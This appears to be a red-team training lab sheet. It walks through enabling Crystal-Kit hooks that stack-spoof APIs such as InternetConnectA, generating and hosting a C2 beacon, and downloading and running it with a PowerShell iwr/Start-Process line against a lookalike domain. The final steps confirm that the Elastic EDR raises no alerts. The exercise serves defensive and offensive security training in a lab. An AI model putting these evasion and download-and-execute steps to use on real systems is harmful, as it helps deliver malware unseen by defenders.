!INSTRUCTIONS[](https://raw.githubusercontent.com/ZeroPointSecurity/LabContent/refs/heads/main/header.md)

# Introduction

Hello @lab.User.FirstName @lab.User.LastName.

The objective of this lab is to enable runtime evasion for API calls such as InternetConnectA.  The changes required for load-time evasion made in the previous lab have been applied automatically.

Log into @lab.VirtualMachine(attacker-desktop).SelectLink with the password +++@lab.VirtualMachine(attacker-desktop).Password+++.

===

# Enable hooks

1. [ ] Open *C:\Tools\Crystal-Kit* in VSCode.
4. [ ] Open *udrl > pico.spec*.
6. [ ] Uncomment every *addhook* and *attach* command.
7. [ ] Save the changes.

===

# Build & test payload

1. [ ] Generate a new payload.
    1. **Payloads > Windows Stageless Payload**.
    2. Select the HTTP listener.
    3. Click **Generate**.
    4. Save to *C:\Payloads\beacon_x64.exe*.

4. [ ] Host the payload on the Team Server's web server.
    1. **Site Management > Host File**
    2. File: +++C:\Payloads\beacon_x64.exe+++.
    3. Local URI: +++/beacon_x64.exe+++.
    4. Click **Launch**.

5. [ ] Switch to @lab.VirtualMachine(lon-wkstn-1).SelectLink and login with +++@lab.VirtualMachine(lon-wkstn-1).Password+++.
6. [ ] Download and execute the payload.
    
    ```powershell
    iwr -Uri "http://www.bleepincomputer.com/beacon_x64.exe" -OutFile "C:\Users\pchilds\Downloads\beacon_x64.exe"
    Start-Process -FilePath "C:\Users\pchilds\Downloads\beacon_x64.exe"
    ```


7. [ ] Leave the Beacon running for a few minutes.
8. [ ] Open Edge and browse to +++https://10.10.120.200:5601+++.
9. [ ] Login with +++elastic+++ as both the username and password.
10. [ ] From the menu on the left, click **Alerts** under the **Security** heading.

	> [!hint] You shouldn't see any alerts!

<br />

> [!knowledge] In this lab, you have used Crystal Kit to stack spoof 'sensitive' APIs, like InternetConnectA.